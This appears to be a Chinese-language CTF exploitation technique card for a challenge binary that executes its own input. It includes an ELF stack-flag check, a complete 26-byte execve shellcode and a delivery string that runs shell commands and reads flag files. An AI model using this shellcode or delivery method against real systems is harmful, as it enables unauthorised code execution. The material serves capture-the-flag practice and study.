---
id: call-buf-input-as-code-shellcode-shape
name: call *buf 型「输入即代码」题：先判形态再投 shellcode，别套溢出模板
description: main 里 read(0,buf,N) 后 call *rax 直接执行输入时，无溢出可算、无 win 可跳；用 GNU_STACK flags 判栈可执行，投 26 字节 execve shellcode 一次拿 shell。
tags: [pwn, reverse, harvested]
stage: search
domain: [pwn, reverse]
phase: expert
source: harvested
imported_at: 2026-12-04
---

# call *buf 型「输入即代码」题：先判形态再投 shellcode，别套溢出模板

## 触发信号
- `main` 反汇编形如：`sub rsp,0x410` / `lea rax,[rbp-0x410]` / `mov edx,0x400` / `mov rsi,rax` / `mov edi,0` / `call read@plt` / `test eax,eax` / `jle ...` / `lea rax,[rbp-0x410]` / `call *%rax`。
- 读长度 **等于** 缓冲区大小（0x400 == 0x400），缓冲区在 `rbp-0x410`，返回地址在 `rbp+8` → **根本没有溢出窗口**，算 padding 是白费。
- `nm` 里只有 `main` + libc 桩（puts/setbuf/read/__libc_start_main/__cxa_finalize），**无 win/backdoor**，`.rodata` 只有一句提示文案（如 `Show me your magic!`），无 `/bin/sh`、无 `cat flag`。
- 团队按「栈溢出 → 覆盖 saved rbp/ret → ret2win」推进，找不到 win、找不到偏移，开始怀疑附件被裁。

## 步骤
1. **先判形态，别先算偏移**。看到 `call *%rax`（或 `call *%rdx`）且 rax 来自 `lea rax,[rbp-N]`（即刚被 read 填过的缓冲区）→ 这是 **ret2shellcode 的变体：输入即代码**，不需要覆盖任何返回地址，也不需要 PIE 基址（跳转目标就是缓冲区本身）。
2. **判栈可执行性（唯一未知项）**。无 binutils 时手工解 program header：
   ```python
   import struct
   d=open('attachment.bin','rb').read()
   phoff=struct.unpack_from('<Q',d,0x20)[0]; phes=struct.unpack_from('<H',d,0x36)[0]; phn=struct.unpack_from('<H',d,0x38)[0]
   for i in range(phn):
       o=phoff+i*phes; t,f=struct.unpack_from('<II',d,o)
       if t==0x6474e551: print('GNU_STACK flags',f)   # 7 = RWX → 栈可执行
   ```
   `flags=7` 即 RWX。注意该段 `filesz=memsz=0` 是**正常现象**（PT_GNU_STACK 只是标记，不占文件内容），不要因为「段大小为 0」就判成弱证据/不可执行。
3. **运行时二次确认（廉价）**：先发 8 字节 `41`×8。回显提示后出现 `dumped core`/SIGSEGV 说明 `call *buf` 确实执行了输入（`0x41` 是 `inc ecx` 类无效指令流），而不是「输入被丢弃」。这一步同时排除了「有长度门槛/输入过滤」。
4. **投 26 字节无空字节 execve shellcode**（`\x00` 会截断不了 read，但保持无空字节便于复用）：
   ```
   4831d2                xor rdx,rdx
   52                    push rdx
   48bb2f62696e2f2f7368  mov rbx,0x68732f2f6e69622f   ; "/bin//sh"
   53                    push rbx
   4889e7                mov rdi,rsp
   4831f6                xor rsi,rsi
   6a3b 58               push 0x3b; pop rax
   0f05                  syscall
   ```
   自检：`len(sc)==26`、`b'\x00' not in sc`、`b'\x0a' not in sc`（含换行会被 shell 当命令分隔，见坑）。
5. **一次投递 = shellcode + `\n` + 命令串**（`;` 串联，末尾 `echo END` 做结束标记）：
   `sc + b'\n' + b'id; ls -la /; cat /flag /flag.txt; echo END\n'`。用 hex 投递，避免二进制字节被文本层改写。
6. **回显里出现 `: 1: H1...: not found` 是正常噪声**：shell 把 shellcode 尾部残留字节当命令名执行了。判据是「后面有没有 `uid=` / 目录列表 / flag」，不是「第一行是否干净」。

## 证据
- 手工解析：`0x6474e551 flags 7 filesz 0 memsz 0`（GNU_STACK RWX）、`0x6474e552 flags 4`（GNU_RELRO）。
- 反汇编：`main@0x1155` 为 `sub rsp,0x410` / `read(0,rbp-0x410,0x400)` / `call *%rax`；`.text` 内无 `syscall(0f 05)`、无 `jmp rsp(ff e4)`，导入仅 puts/setbuf/read → 只能靠自带 shellcode。
- 远程实测：8 字节 `41`×8 → 提示后 core dump（证明输入被执行）；26 字节 shellcode + 命令 → `uid=1000(ctf)`、根目录列表、`cat /flag /flag.txt` 输出 flag。

## 坑
- **别去算 padding**：read 长度 == 缓冲区大小，没有溢出；把精力放在 shellcode 与栈可执行性上。
- **别把 GNU_STACK 的 filesz/memsz=0 当「栈不可执行」的证据**：判据只有 `p_flags` 的 X 位。
- **shellcode 后紧跟的 `\n` 会被 shell 当命令分隔**：第一次投递若把命令拼在 shellcode 同一行（无 `\n` 分隔），整串会被当成一条命令名 → `not found`，看起来像「shellcode 没生效」。正确做法是 shellcode 后先 `\n` 再写命令。
- **别分两次 send_input**：第一次返回后连接状态不确定，第二次可能落到新连接；一次投递 shellcode+命令。
- **PIE 不影响**：跳转目标是栈缓冲区，不需要泄露代码基址；shellcode 内也不要写绝对地址。
